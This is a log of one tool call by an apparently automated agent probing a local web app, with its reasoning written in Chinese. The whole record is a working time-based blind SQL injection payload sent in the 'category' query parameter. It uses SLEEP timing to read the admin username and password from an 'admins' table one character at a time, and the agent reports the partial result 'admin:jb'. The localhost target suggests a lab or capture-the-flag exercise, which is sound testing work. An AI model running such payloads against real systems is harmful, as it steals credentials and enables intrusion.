# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 确认第8字符是否为b(98)以完成admin:jb前缀提取

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 若延迟\u003e3s则第8字符确认为b(98), 否则为c(99)","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"category=Nature' AND IF(ASCII(SUBSTRING((SELECT CONCAT(username,0x3a,password) FROM admins LIMIT 1),8,1))=98,SLEEP(3),0)-- -","redirect-times":0,"show-request":"yes","timeout":20,"url":"http://127.0.0.1:32843/index.php"},"human_readable_thought":"确认第8字符是否为b(98)以完成admin:jb前缀提取","identifier":"sqli_time_blind_char8_confirm","next_movements":[{"id":"sqli_category_detect","op":"doing"}]}
```

